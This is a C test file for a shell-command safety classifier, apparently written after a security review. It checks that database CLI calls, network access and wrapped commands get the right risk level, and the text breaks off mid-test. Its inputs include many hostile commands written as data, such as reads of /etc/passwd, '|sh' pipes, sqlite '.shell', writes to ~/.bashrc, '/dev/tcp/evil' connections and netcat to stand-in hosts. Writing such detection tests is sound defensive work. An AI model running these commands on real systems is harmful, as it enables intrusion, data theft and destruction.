/* tests/test_cmd_classify_rework.c
 *
 * Security review 2026-12-05, second round (a claude-fable-5-2 review of
 * 3f23eff): the database CLIs are an ALLOW-LIST (Read only when every option,
 * the one statement and every function call is provably harmless), the
 * network marker reads decoded words and peeled command prefixes, and the
 * secret-file rules cover globs, query strings and flag values.
 *
 * Every input of the reviewer's probe files that carries an expectation is a
 * case below, asserted under both the Linux and the Unknown ruleset. */
#include "test_framework.h"
#include "cmd_classify.h"
#include "cmd_policy.h"
#include <stdio.h>
#include <string.h>

static const CmdPlatform both[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };

static int rw_level(const char *cmd, CmdPlatform plat, CmdSafetyLevel want)
{
    CmdSafetyLevel got = cmd_classify(cmd, plat);
    if (got != want)
        printf("  level mismatch: [%s] platform %d: got %d want %d\n", cmd, (int)plat,
               (int)got, (int)want);
    return got == want;
}

/* The worst class in the mask, the sensitive bit and the reason. */
static int rw_mark(const char *cmd, CmdPlatform plat, int want_marker, const char *reason)
{
    char r[CMD_REASON_MAX];
    r[0] = '\0';
    unsigned m = cmd_classify_mask_session_ex(cmd, plat, 0, r, sizeof r);
    int got = (m & CMD_MASK_SENSITIVE) != 0;
    int ok = got == want_marker && (!reason || !want_marker || strcmp(r, reason) == 0);
    if (!ok)
        printf("  marker mismatch: [%s] platform %d: marker %d want %d, reason \"%s\"%s%s\n",
               cmd, (int)plat, got, want_marker, r, reason ? " want " : "", reason ? reason : "");
    return ok;
}

static int rw_all(const char *const *cmds, CmdSafetyLevel want)
{
    int ok = 1;
    for (int i = 0; cmds[i]; i++)
        for (int k = 0; k < 2; k++)
            if (!rw_level(cmds[i], both[k], want)) ok = 0;
    return ok;
}

static int rw_all_marked(const char *const *cmds, int want)
{
    int ok = 1;
    for (int i = 0; cmds[i]; i++)
        for (int k = 0; k < 2; k++)
            if (!rw_mark(cmds[i], both[k], want, NULL)) ok = 0;
    return ok;
}

/* ===== H1: database CLIs ===== */

int test_rw_db_read_allow_list(void) {
    TEST_BEGIN();
    static const char *const reads[] = {
        "mysql -e \"SELECT * FROM users\"", "mysql -u root -e 'SHOW TABLES'",
        "mysql -e \"SELECT 1;\"", "mysql -e \"describe users\"",
        "mysql -e \"show create table t\"", "mysql -sNe \"select count(*) from t\"",
        "mysql -N -B -e \"select 1\"", "mysql -uroot -psecret -e \"show databases\"",
        "mysql -e \"SELECT COUNT(*) FROM t WHERE created_at > NOW() - INTERVAL 1 DAY\"",
        "mysql -e \"select * from t where status='deleted'\"",
        "mysql -e \"SHOW ENGINE INNODB STATUS\"", "mysql -D prod -e \"SELECT @@version\"",
        "mysql --execute=\"select 1\"", "mysql --execute \"select 1\"",
        "mysql --exec=\"select 1\"", "mysql -e 'SHOW SLAVE STATUS\\G'",
        "mysql -e \"SHOW TABLES\" prod", "mysql -e\"select 1\"", "mysql --version",
        "mariadb -e \"select 1\"", "mariadb --version",
        "psql -c \"SELECT 1\"", "psql -U me -d app -c \"SELECT count(*) FROM t\"",
        "psql -c '\\dt'", "psql -c '\\l'", "psql -c '\\conninfo'", "psql -c '\\d users'",
        "psql -Atc \"select 1\"", "psql -qAtc \"select 1\"", "psql -XAtc \"SELECT 1\"",
        "psql -U postgres -d app -t -A -c \"select version()\"",
        "psql -x -c \"select * from pg_stat_activity\"",
        "psql -c \"select * from pg_settings\"", "psql --version", "psql --command=\"select 1\"",
        "psql --comm=\"select 1\"", "psql -p 5433 -c \"select 1\"",
        "sqlite3 db \"select 1\"", "sqlite3 db 'select name from sqlite_master'",
        "sqlite3 db .tables", "sqlite3 -readonly db \".schema users\"",
        "sqlite3 db .schema", "sqlite3 -header -column db \"select * from t limit 5\"",
        "sqlite3 --version",
        "redis-cli GET key", "redis-cli -p 6379 KEYS 'a*'", "redis-cli INFO",
        "redis-cli INFO replication", "redis-cli -n 2 ttl k", "redis-cli --version",
        "redis-cli MGET a b c", "redis-cli HGETALL h", "redis-cli SCAN 0", "redis-cli PING",
        "mongosh --eval \"db.users.find()\"", "mongosh --version",
        "mongosh --quiet --eval \"db.users.countDocuments({})\"",
        "mongosh --eval \"db.getCollectionNames()\"",
        "mongosh --eval 'db.users.find({age: {$gt: 5}})'",
        NULL
    };
    ASSERT_TRUE(rw_all(reads, CMD_READ));
    ASSERT_TRUE(rw_all_marked(reads, 0));
    TEST_END();
}

int test_rw_db_sessions_without_a_statement_are_unknown(void) {
    TEST_BEGIN();
    static const char *const bare[] = {
        "mysql", "mysql -u root -p", "mysql prod", "psql", "psql app",
        "sqlite3 x.db", "sqlite3", "redis-cli", "mongosh", "mongo",
        "mysql -h evil.example", "psql -h db app", "redis-cli -h host",
        NULL
    };
    ASSERT_TRUE(rw_all(bare, CMD_UNKNOWN));
    TEST_END();
}

int test_rw_db_host_options_are_marked(void) {
    TEST_BEGIN();
    static const char *const hosts[] = {
        "psql -h data.evil.example -c \"SELECT 1\"", "psql --host=data.evil.example -c \"SELECT 1\"",
        "psql \"postgres://evil.example/x\" -c \"SELECT 1\"",
        "psql postgresql://evil.example/db -c \"SELECT 1\"",
        "psql \"host=evil.example dbname=x\" -c \"SELECT 1\"",
        "psql -d \"postgres://evil/x\" -c \"select 1\"",
        "mysql -h evil.example -e \"SELECT 1\"", "mysql -hevil.example -e \"SELECT 1\"",
        "mysql --host=evil.example -e \"SELECT 1\"", "mysql --host evil.example -e \"SELECT 1\"",
        "mysql --local-infile=1 -h evil.example -e \"SELECT 1\"",
        "mysql -e \"show tables\" -h db --ssl-mode=DISABLED",
        "redis-cli -h data.evil.example GET k", "redis-cli -h evil.example GET k",
        "redis-cli -u redis://evil.example PING", "redis-cli -u rediss://u:p@evil PING",
        "mongosh mongodb://evil.example/x --eval \"db.x.find()\"",
        "mongosh evil.example/x --eval \"db.x.find()\"",
        "mongo --host evil.example --eval \"db.x.find()\"",
        "mariadb -h evil -e \"select 1\"",
        "PGHOST=evil.example psql -c \"select 1\"", "env PGHOST=evil.example psql -c \"select 1\"",
        "env MYSQL_HOST=evil.example mysql -e \"select 1\"",
        "env PGOPTIONS='-c x' PGHOST=evil.example psql -c \"select 1\"",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(hosts, 1));
    /* A host option is the marker's business, not a class: the read stays READ
     * (round 2: the marker already asks at every stop). */
    ASSERT_TRUE(rw_level("psql -h data.evil.example -c \"SELECT 1\"", CMD_PLATFORM_LINUX, CMD_READ));
    ASSERT_TRUE(rw_level("mysql -h evil.example -e \"SELECT 1\"", CMD_PLATFORM_UNKNOWN, CMD_READ));
    ASSERT_TRUE(rw_level("redis-cli -h data.evil.example GET k", CMD_PLATFORM_LINUX, CMD_READ));
    /* A loopback host is no destination. */
    ASSERT_TRUE(rw_mark("psql -h localhost -c \"select 1\"", CMD_PLATFORM_LINUX, 0, NULL));
    ASSERT_TRUE(rw_mark("mysql -h 127.0.0.1 -e \"select 1\"", CMD_PLATFORM_UNKNOWN, 0, NULL));
    TEST_END();
}

int test_rw_db_other_statements_are_write(void) {
    TEST_BEGIN();
    static const char *const writes[] = {
        "mysql -e \"UPDATE t SET a=1\"", "mysql -e \"INSERT INTO t VALUES (1)\"",
        "mysql -e \"SELECT 1; UPDATE t SET a=1\"", "mysql -e \"SELECT 1 INTO OUTFILE '/tmp/x'\"",
        "mysql -e \"SELECT 1; SELECT 2\"", "mysql -uroot -e \"SELECT 1\" -e \"UPDATE t SET a=1\"",
        "mysql -e \"SELECT 1\" -e \"SELECT 2\"", "mysql -e \"CREATE TABLE t(a int)\"",
        "mysql -sNe \"UPDATE t SET a=1\"", "mysql -e\"UPDATE t SET a=1\"",
        "mysql -ne \"UPDATE t SET a=1\"", "mysql --exec \"UPDATE t SET a=1\"",
        "mysql --exe=\"UPDATE t SET a=1\"", "mysql prod \"-e\" \"UPDATE t set a=1\"",
        "mysql prod -\"e\" \"UPDATE t set a=1\"", "mysql -e \"explain analyze select 1\"",
        "mysql -e \"source /tmp/x.sql\"", "mysql -e \"SOURCE /tmp/x.sql\"",
        "mysql -e \"do sleep(1)\"", "mysql db -e \"handler t open\"",
        "mysql -e \"select load_file('/etc/passwd')\"", "mysql -e \"SELECT sys_exec('id')\"",
        "mysql -e \"SELECT 1 UNION SELECT sys_eval('id')\"",
        "mysql -e \"SELECT SLEEP(100)\"", "mysql -e \"SELECT * FROM t FOR UPDATE\"",
        "mysql --init-command=\"UPDATE t SET a=1\" -e \"SELECT 1\"",
        "mysql --init-command \"SET x=1\" -e \"SELECT 1\"",
        "mysql --tee=/tmp/x -e \"SELECT 1\"", "mysql -e \"SELECT 1\" --tee /tmp/x",
        "mysql --defaults-file=/tmp/evil.cnf -e \"SELECT 1\"",
        "mysql --defaults-extra-file=/tmp/evil.cnf -e \"SELECT 1\"",
        "mysql --plugin-dir=/tmp/evil --default-auth=evil -e \"SELECT 1\"",
        "mysql -e \"SELECT 1\" -T", "mysql --bogus-option -e \"select 1\"",
        "mysql -e \"select 1 -- x\"", "mysql -e \"select /* x */ 1\"",
        "mysql --delimiter=x -e \"SELECT 1 x UPDATE t SET a=1\"",
        "mysql db < dump.sql", "mysql db < /tmp/x.sql", "mysql 0</tmp/x.sql",
        "mysql <<< \"select 1\"", "mysql < <(echo \"DROP TABLE t\")",
        "psql -c \"UPDATE t SET a=1\"", "psql -f script.sql", "psql --file=script.sql",
        "psql db < dump.sql", "psql -c \"EXPLAIN ANALYZE UPDATE t SET a=1\"",
        "psql -c \"SELECT 1; SELECT 2\"", "psql -c \"CREATE TABLE t(a int)\"",
        "psql -qc \"UPDATE t SET a=1\"", "psql -c \"SELECT pg_read_file('/etc/passwd')\"",
        "psql -c \"SELECT 1\" -o /etc/cron.d/x", "psql -c \"SELECT 1\" --output=/etc/cron.d/x",
        "psql -c \"SELECT 1\" -L /tmp/log", "psql -c \"SELECT 1\" --log-file=/home/u/.bashrc",
        "psql -L /home/u/.profile -c \"SELECT 1\"", "psql -c \"SELECT 'x'\" -o /home/u/.bashrc",
        "psql -c \"select 1\" -o ~/.ssh/authorized_keys",
        "psql -c \"SELECT nextval('s')\"", "psql -c \"SELECT setval('s', 1)\"",
        "psql -c \"SELECT set_config('log_statement','none',false)\"",
        "psql -c \"SELECT myschema.cleanup()\"", "psql -c \"SELECT pg_reload_conf()\"",
        "psql -c \"SELECT pg_promote()\"", "psql -c \"SELECT pg_stat_reset()\"",
        "psql -c \"select query_to_xml('select 1',true,true,'')\"",
        "psql -c \"SELECT \\\"lo_unlink\\\"(1)\"",
        "psql -c '\\dt;select 1'", "psql -c '\\o /tmp/x'", "psql -c '\\copy t to /tmp/x'",
        "psql -c '\\set x 1'", "psql -c '\\d users; \\d x'",
        "sqlite3 db \"insert into t values (1)\"", "sqlite3 db \".output /tmp/x\"",
        "sqlite3 db \".import f t\"", "sqlite3 db \"select 1; select 2\"",
        "sqlite3 db < dump.sql", "sqlite3 -init x.sql db", "sqlite3 db \"pragma table_info(t)\"",
        "sqlite3 x.db \"select 1\" \".tables\"",
        "sqlite3 db \".schema users x\"",
        "redis-cli SET k v", "redis-cli -h host DEL k", "redis-cli HSET h f v",
        "redis-cli CONFIG GET x", "redis-cli CONFIG GET requirepass",
        "redis-cli --pipe", "redis-cli --rdb /tmp/x", "redis-cli -x SET k",
        "mongosh --eval \"db.users.insertOne({a:1})\"", "mongosh script.js",
        "mongosh --file x.js", "mongosh --eval \"db.users.find().forEach(print)\"",
        "mongosh --eval \"db.users.find({a: b})\"", "mongosh --eval 'db.users.find({$where: \"x\"})'",
        "mongosh --eval \"db.getSiblingDB('x').users.find()\"",
        "echo \"DROP TABLE x\" | mysql", "cat x.sql | mysql prod", "cat x.sql | psql",
        "echo \"FLUSHALL\" | redis-cli", "echo \".shell id\" | sqlite3 x.db",
        "cat x | sqlite3 x.db", "echo x | mysql -e \"select 1\"",
        "printf 'FLUSHALL\\r\\n' | redis-cli --pipe GET x",
        "echo \"DROP TABLE t\" | mysql --help",
        NULL
    };
    for (int i = 0; writes[i]; i++)
        for (int k = 0; k < 2; k++) {
            CmdSafetyLevel got = cmd_classify(writes[i], both[k]);
            if (got < CMD_WRITE)
                printf("  not WRITE: [%s] platform %d: got %d\n", writes[i], (int)both[k], (int)got);
            ASSERT_TRUE(got >= CMD_WRITE);
        }
    /* Exactly WRITE, not CRITICAL, for the plain cases the review names. */
    static const char *const exact[] = {
        "mysql -e \"UPDATE t SET a=1\"", "mysql -e \"SELECT 1; SELECT 2\"", "mysql db < dump.sql",
        "mysql -e \"source /tmp/x.sql\"", "psql -f script.sql", "psql -c \"SELECT 1\" -o /etc/cron.d/x",
        "psql -L /home/u/.profile -c \"SELECT 1\"", "mysql --init-command=\"UPDATE t SET a=1\" -e \"SELECT 1\"",
        "mysql --tee=/tmp/x -e \"SELECT 1\"", "redis-cli CONFIG GET x",
        "echo \"DROP TABLE x\" | mysql", "cat x.sql | psql", "echo \"FLUSHALL\" | redis-cli",
        "echo \".shell id\" | sqlite3 x.db", "printf 'FLUSHALL\\r\\n' | redis-cli --pipe GET x",
        "sqlite3 x.db \"select 1\" \".tables\"", "sqlite3 db < dump.sql", "sqlite3 -init x.sql db",
        "mysql -e \"SELECT 1 INTO OUTFILE '/tmp/x'\"", "redis-cli SET k v", "mongosh script.js",
        NULL
    };
    ASSERT_TRUE(rw_all(exact, CMD_WRITE));
    TEST_END();
}

int test_rw_db_arbitrary_command_and_destructive_are_critical(void) {
    TEST_BEGIN();
    static const char *const crit[] = {
        "mysql --init-command=\"DROP DATABASE prod\" -e \"SELECT 1\"",
        "mysql -e \"SELECT 1 \\! id\"", "mysql -e \"\\! id\"", "mysql -e \"system id\"",
        "mysql -e \"SELECT 1 \\. /tmp/x.sql\"", "mysql -e \"\\. /tmp/x.sql\"",
        "mysql --pager=\"sh -c id\" -e \"SELECT 1\"",
        "mysql -sNe \"DROP DATABASE prod\"", "mysql -e \"DROP TABLE users\"",
        "mysql -e \"SELECT 1; DROP DATABASE prod\"", "mysql -e \"DELETE FROM t\"",
        "mysql -e \"TRUNCATE t\"", "mysql -e \"ALTER TABLE t ADD c int\"",
        "psql -Atc \"DROP TABLE t\"", "psql -c \"TRUNCATE t\"", "psql -c \"DELETE FROM t\"",
        "psql -c \"ALTER USER x SUPERUSER\"",
        "psql -c '\\dt `id`'", "psql -c '\\d `touch /tmp/pwn`'", "psql -c '\\conninfo `id`'",
        "psql -c '\\l `id`'", "psql -c '\\! id'", "psql -c '\\i /tmp/x.sql'",
        "psql -c \"SELECT 1\" -o '|sh'", "psql -c \"SELECT 1\" -o '|id'",
        "psql -c \"SELECT 1\" --output='|sh'", "psql -o '|sh' -c \"SELECT 1\"",
        "psql -c \"SELECT 'touch /tmp/pwn'\" -At -o '|sh'",
        "psql -c \"SELECT lo_unlink(1)\"", "psql -c \"SELECT lo_from_bytea(0,'x')\"",
        "psql -c \"SELECT pg_terminate_backend(pid) FROM pg_stat_activity\"",
        "psql -c \"SELECT pg_read_file('/etc/passwd')\"",
        "psql -c \"SELECT pg_file_write('/tmp/x','y',false)\"",
        "psql -c \"SELECT pg_catalog.pg_file_unlink('/x')\"",
        "psql -c \"COPY (SELECT 1) TO PROGRAM 'id'\"", "psql -c \"COPY t FROM PROGRAM 'id'\"",
        "psql \"postgres://evil.example/x\" -c '\\dt `id`'",
        "sqlite3 x.db \".shell id\"", "sqlite3 x.db \".system id\"", "sqlite3 x.db \".load /tmp/evil.so\"",
        "sqlite3 -cmd \".shell id\" x.db", "sqlite3 x.db -cmd \".shell id\" \"select 1\"",
        "sqlite3 x.db \"select 1\" -cmd \".shell id\"",
        "sqlite3 x.db \"select writefile('/home/u/.bashrc','id')\"",
        "sqlite3 :memory: \"select edit('id >/tmp/p','sh')\"",
        "sqlite3 x.db \"select readfile('/etc/passwd')\"",
        "sqlite3 db \"DELETE FROM t\"",
        "redis-cli FLUSHALL", "redis-cli flushdb", "redis-cli CONFIG SET dir /tmp",
        "redis-cli -h host SHUTDOWN", "redis-cli DEBUG SEGFAULT", "redis-cli EVAL 'return 1' 0",
        "redis-cli MODULE LOAD /tmp/x.so", "redis-cli SCRIPT FLUSH", "redis-cli SLAVEOF host 1",
        "mongosh --eval \"db.x.find({a:require('child_process').execSync('id')})\"",
        "mongo --eval 'db.x.find(runProgram(\"id\"))'", "mongosh --eval \"load('/tmp/x.js')\"",
        "mongosh --eval \"db.dropDatabase()\"", "mongosh --eval \"db.users.drop()\"",
        NULL
    };
    ASSERT_TRUE(rw_all(crit, CMD_CRITICAL));
    TEST_END();
}

int test_rw_db_reason_names_the_cause(void) {
    TEST_BEGIN();
    char r[256];
    (void)cmd_classify_ex("sqlite3 x.db \".shell id\"", CMD_PLATFORM_LINUX, r, sizeof r);
    ASSERT_STR_EQ(r, "runs a shell command via sqlite3");
    (void)cmd_classify_ex("mysql -e \"SELECT 1; SELECT 2\"", CMD_PLATFORM_LINUX, r, sizeof r);
    ASSERT_STR_EQ(r, "more than one SQL statement via mysql");
    (void)cmd_classify_ex("mysql", CMD_PLATFORM_LINUX, r, sizeof r);
    ASSERT_STR_EQ(r, "opens a session or reads statements from stdin via mysql");
    (void)cmd_classify_ex("echo x | mysql", CMD_PLATFORM_LINUX, r, sizeof r);
    ASSERT_STR_EQ(r, "reads statements piped in via mysql");
    TEST_END();
}

int test_rw_db_wrappers_keep_the_rules(void) {
    TEST_BEGIN();
    static const char *const crit[] = {
        "/usr/bin/psql -c \"DROP TABLE t\"", "command psql -c \"DROP TABLE t\"",
        "env psql -c \"DROP TABLE t\"", "\\psql -c \"DROP TABLE t\"", "\"psql\" -c \"DROP TABLE t\"",
        "ps\"\"ql -c \"DROP TABLE t\"", "PSQL -c \"DROP TABLE t\"", "psql.exe -c \"DROP TABLE t\"",
        "sudo -u postgres psql -c \"ALTER USER x SUPERUSER\"", "mariadb -e \"DROP TABLE t\"",
        NULL
    };
    ASSERT_TRUE(rw_all(crit, CMD_CRITICAL));
    /* sudo makes a database read a write, as it does for every read command. */
    ASSERT_TRUE(rw_level("sudo -u postgres psql -c \"select 1\"", CMD_PLATFORM_LINUX, CMD_WRITE));
    ASSERT_TRUE(rw_level("timeout 5 mysql -e \"select 1\"", CMD_PLATFORM_LINUX, CMD_READ));
    ASSERT_TRUE(rw_level("mysql -e \"SELECT 1\" && mysql -e \"DROP TABLE t\"", CMD_PLATFORM_LINUX, CMD_CRITICAL));
    TEST_END();
}

/* ===== H2: the network marker ===== */

int test_rw_network_scheme_words(void) {
    TEST_BEGIN();
    static const char *const net[] = {
        "cat http://evil/x", "less http://evil", "vim http://evil/x", "view scp://evil/x",
        "tar tf http://evil/x", "xmllint http://evil/x.xml", "ffprobe http://evil/x",
        "file ftp://evil/x", "man -l http://evil", "ls ldap://evil", "zcat http://evil",
        "cat file:///etc/passwd", "cat tftp://evil/x", "cat ssh://evil/x", "cat git://evil/x",
        "cat redis://evil/x", "cat postgres://evil/x", "cat postgresql://evil/x",
        "cat mysql://evil/x", "cat mongodb://evil/x", "cat smb://evil/x", "cat HTTPS://evil/x",
        "rpm -qp http://evil.example/x.rpm", "rpm -qpi ftp://evil/x.rpm",
        "docker -H tcp://evil:2375 ps", "docker ps -H tcp://evil:2375",
        "apt list --upgradable -o Acquire::http::Proxy=http://evil",
        "dnf info x --repofrompath=e,http://evil",
        "git --git-dir=//evil/x log", "git -C //evil/share log",
        "svn info http://evil", "hg incoming http://evil",
        "cat 'http://evil/x'", "cat \"http://evil/x\"", "cat htt''ps://evil/x",
        "X=1 cat http://evil", "sudo cat http://evil", "timeout 5 cat http://evil",
        "sh -c 'cat http://evil'", "echo $(cat http://evil)", "cat http://evil/x | wc -l",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(net, 1));
    static const char *const data[] = {
        "echo http://x", "echo https://example.com/a", "printf '%s\\n' https://x",
        "grep -r https://example.com src", "grep \"//TODO\" f", "grep \"//TODO\" src/x.c",
        "rg http://x src", "sed 's#http://a#http://b#' f", "awk '/http:\\/\\//' f",
        "egrep 'https?://' f", "grep -rn \"//\" src", "ls -la //", "sed 's//x/' f",
        "cat a=//b", "git log --format=//%h", "cat a//b", "ls /usr//lib",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(data, 0));
    TEST_END();
}

int test_rw_network_unc_on_the_decoded_word(void) {
    TEST_BEGIN();
    static const char *const unc[] = {
        "cat $'//evil/share/x'", "ls \\\\\\\\evil\\\\share", "ls \"\\\\\\\\evil\\\\share\"",
        "ls \"\\\\\\\\evil\\share\"", "cat $'\\\\\\\\evil\\\\share\\\\x'",
        "cat $'\\x5c\\x5cevil\\x5cshare'", "cat /\\/evil/share/x", "cat /\"/\"evil/share/x",
        "cat /'/'evil/share", "cat x //evil/s", "cat -- //evil/s", "cat --file=//evil/s",
        "head -n1 //evil/s/x", "cat<//evil/share/x", "cat < //evil/share/x",
        "ls -d //evil/sh*", "test -e //evil/share", "[ -e //evil/share ]", "stat //evil/x",
        "wc -l //evil/x", "md5sum //evil/x", "file //evil/x", "diff //evil/a b",
        "ls //?/UNC/evil/share", "ls '//?/UNC/evil/share'", "cat //evil/share/x",
        "echo hi > //evil/x", "echo hi >> //evil/x", "ls //evil/share",
        "grep x //evil/f", "sed -n p //evil/x", "find //evil/share -name x",
        "tail -f //evil/x", "less //evil/x",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(unc, 1));
    ASSERT_TRUE(rw_mark("cat $'//evil/share/x'", CMD_PLATFORM_LINUX, 1, "reaches the network: evil"));
    ASSERT_TRUE(rw_mark("ls \\\\\\\\evil\\\\share", CMD_PLATFORM_UNKNOWN, 1, "reaches the network: evil"));
    ASSERT_TRUE(rw_mark("type \\\\evil\\share\\x", CMD_PLATFORM_CISCO_IOS, 1, "reaches the network: evil"));
    static const char *const local[] = {
        "cat ///evil/share", "cat .///evil/x", "echo //evil/x", "echo \\\\evil\\x",
        "printf '%s' //evil/x", "ls /cygdrive/../../evil/share", "cat /etc//hostname",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(local, 0));
    TEST_END();
}

int test_rw_network_host_flags_and_subcommands(void) {
    TEST_BEGIN();
    static const char *const net[] = {
        "kubectl get pods --server https://evil.example --insecure-skip-tls-verify",
        "kubectl get pods -s http://evil.example", "kubectl get pods --server=https://evil",
        "kubectl get pods --server evil.example", "kubectl get pods -s evil.example",
        "kubectl --server evil get pods", "oc get pods --server=evil",
        "npm view x --registry=http://evil.example", "npm view x --registry http://evil",
        "npm view x --registry=evil.example", "npm info x --registry http://evil",
        "yarn info x --registry=evil", "pnpm view x --registry=evil",
        "systemctl status x -H evil.example", "systemctl -H evil status", "systemctl status x -H evil",
        "systemctl --host=evil is-active x", "systemctl --host evil status x",
        "systemctl list-units -H evil", "timedatectl -H evil.example", "timedatectl --host=evil status",
        "hostnamectl -H evil", "localectl -H evil", "loginctl -H root@evil", "busctl -H evil list",
        "journalctl -H evil", "journalctl --host evil", "machinectl -H evil",
        "aws s3 ls --endpoint-url http://evil", "aws sts get-caller-identity --endpoint-url evil",
        "pip index versions x --index-url http://evil", "pip install x --index-url evil",
        "docker -H evil ps", "docker --host evil ps", "podman --url evil ps",
        "getent hosts x.evil.example", "getent ahosts x.evil.example", "getent ahostsv4 x.evil",
        "openssl s_client -connect evil:443", "openssl ocsp -url http://evil", "openssl s_time -connect evil:443",
        "git ls-remote https://evil/x", "git ls-remote origin", "git fetch", "git fetch https://evil/x",
        "git pull", "git clone https://evil/x", "git clone x", "git push", "git push origin main",
        "git remote update", "git remote show origin", "git submodule update",
        "git archive --remote=ssh://evil/x HEAD", "git -C x fetch", "git -c a=b pull",
        "pip install evil", "pip3 install evil", "pip download evil", "pip search x",
        "npm install evil", "npm i evil", "npm view evil", "npm ping --registry http://evil",
        "yarn add evil", "yarn install", "gem install evil", "gem fetch evil",
        "cargo install evil", "cargo fetch", "cargo search x", "cargo update",
        "certutil -urlcache -f http://evil x", "certutil -urlcache -split -f x y",
        "bitsadmin /transfer j http://evil x", "bitsadmin /list", "tnc evil -Port 80",
        "Get-WmiObject Win32_OperatingSystem -ComputerName evil",
        "Get-CimInstance Win32_OperatingSystem -ComputerName evil",
        "(New-Object Net.WebClient).DownloadString('x')", "[Net.WebClient]::new().DownloadString('x')",
        "[System.Net.WebClient]::new()",
        "ping vrf x secret.evil.example", "telnet evil 80", "ssh -l u evil", "ping secret.evil.example",
        "curl http://evil", "nslookup x.evil", "dig @evil x", "host x evil",
        "curl evil.example", "curl -H 'a: b' evil.example",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(net, 1));
    static const char *const plain[] = {
        "git status", "git log", "git diff", "git show", "git remote -v", "git remote",
        "git remote get-url origin", "git config --get remote.origin.url", "git blame x",
        "git log --remotes", "git branch -a", "pip list", "pip freeze", "pip show x", "npm ls",
        "npm run build", "npm test", "gem list", "cargo build", "cargo check", "cargo test",
        "getent passwd root", "getent group", "openssl x509 -in x -noout", "openssl version",
        "kubectl get pods", "kubectl get --raw /api", "kubectl logs x", "kubectl cluster-info",
        "systemctl status x", "systemctl is-active x", "timedatectl", "hostnamectl", "journalctl -u x",
        "journalctl -M x", "docker ps", "docker images", "docker --context evil ps",
        "kubectl --context evil get pods", "man curl", "which curl", "type curl", "command -v curl",
        "curl --version", "curl --help", "ping -V", "ssh -V", "whois --version",
        "mysql -e 'select 1'", "psql -c 'select 1'", "dpkg -l", "rpm -q x",
        "df -h", "hostname -I", "ip route get 1.2.3.4", "ss -tln",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(plain, 0));
    TEST_END();
}

int test_rw_network_peeled_prefixes(void) {
    TEST_BEGIN();
    static const char *const net[] = {
        "X=1 curl http://evil", "X=1 Y=2 ping evil", "exec curl http://evil", "exec ping evil",
        "{ ping evil; }", "(ping evil)", "(curl http://evil)", "( ping evil )",
        "busybox ping evil", "busybox wget http://evil", "busybox nc evil 80",
        "busybox nslookup x.evil", "toybox ping evil", "command curl http://evil",
        "env X=1 curl http://evil", "env -i curl http://evil", "nohup ping evil", "time ping -c1 evil",
        "timeout 5 ping evil", "nice ping evil", "stdbuf -o0 ping evil", "sudo -u nobody ping evil",
        "sudo ping evil", "doas dig x.evil", "xargs curl", "echo evil | xargs ping -c1",
        "sh -c \"ping -c1 evil\"", "bash -c 'nslookup x.evil'", "echo $(dig +short x.evil)",
        "echo `host x.evil`", "ls; ping evil", "ls && dig x.evil", "ls | nc evil 80",
        "true || wget http://evil", "if true; then ping evil; fi", "for i in 1; do ping evil; done",
        "while true; do dig x.evil; done", "watch ping evil", "watch -n1 'curl http://evil'",
        "strace ping evil", "find . -exec curl http://evil/{} \\;",
        "find / -name x -exec ping -c1 evil \\;", "ls <(curl http://evil)", "cat <(dig x.evil)",
        "cat < /dev/tcp/evil/80", "cat </dev/tcp/1.2.3.4/80", "exec 3<>/dev/tcp/evil/80",
        "echo x >/dev/tcp/evil/80", "echo x > /dev/udp/evil/53", "head -c1 /dev/tcp/evil/80",
        "ls $(< /dev/tcp/evil/80)", "! ping evil", "eval curl http://evil", "eval \"ping evil\"",
        "\\curl http://evil", "\"curl\" http://evil", "cu\"\"rl http://evil", "c\\url http://evil",
        "CURL http://evil", "Curl.EXE http://evil", "/usr/bin/curl http://evil",
        "ping evil &", "ping evil 2>/dev/null", "2>/dev/null ping evil", "</dev/null ping evil",
        "true && { ping evil; }", "ls|ping evil", "ls &&ping evil", "ls||ping evil",
        "ls $(ping evil)", "ls \"$(ping evil)\"", "ls `ping evil`", "ls <(ping evil)",
        "ls >(nc evil 80)", "cat x | tee >(nc evil 80)", "env PAGER=x ping evil",
        NULL
    };
    ASSERT_TRUE(rw_all_marked(net, 1));
    TEST_END();
}

int test_rw_network_reason_shows_the_destination(void) {
    TEST_BEGIN();
    char r[CMD_REASON_MAX];
    unsigned m;
    m = cmd_classify_mask_session_ex("curl -x proxy.example http://evil.example/", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_TRUE((m & CMD_MASK_SENSITIVE) != 0);
    ASSERT_STR_EQ(r, "reaches the network: evil.example, proxy.example");
    m = cmd_classify_mask_session_ex("curl --proxy http://proxy.example:3128 http://evil.example/x", CMD_PLATFORM_UNKNOWN, 0, r, sizeof r);
    ASSERT_STR_EQ(r, "reaches the network: evil.example, proxy.example");
    m = cmd_classify_mask_session_ex("curl -H 'a: b' -d x https://evil.example/", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_STR_EQ(r, "reaches the network: evil.example");
    m = cmd_classify_mask_session_ex("curl evil.example -H 'a: b'", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_STR_EQ(r, "reaches the network: evil.example");
    /* A long host keeps its tail: that is the domain that receives the data. */
    m = cmd_classify_mask_session_ex(
        "curl http://aaaaaaaaaaaaaaaaaaaaaaaaaaaa.bbbbbbbbbbbbbbbbbbbbbbbbbbbb.cccccccc.attacker.example/",
        CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_TRUE(strlen(r) < CMD_REASON_MAX);
    ASSERT_TRUE(strncmp(r, "reaches the network: ...", 24) == 0);
    ASSERT_TRUE(strcmp(r + strlen(r) - strlen(".attacker.example"), ".attacker.example") == 0);
    m = cmd_classify_mask_session_ex("ping aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.evil.example",
                                     CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_TRUE(strcmp(r + strlen(r) - strlen(".evil.example"), ".evil.example") == 0);
    m = cmd_classify_mask_session_ex("psql -h data.evil.example -c \"SELECT 1\"", CMD_PLATFORM_LINUX, 0, r, sizeof r);
    ASSERT_STR_EQ(r, "reaches the network: data.evil.example");
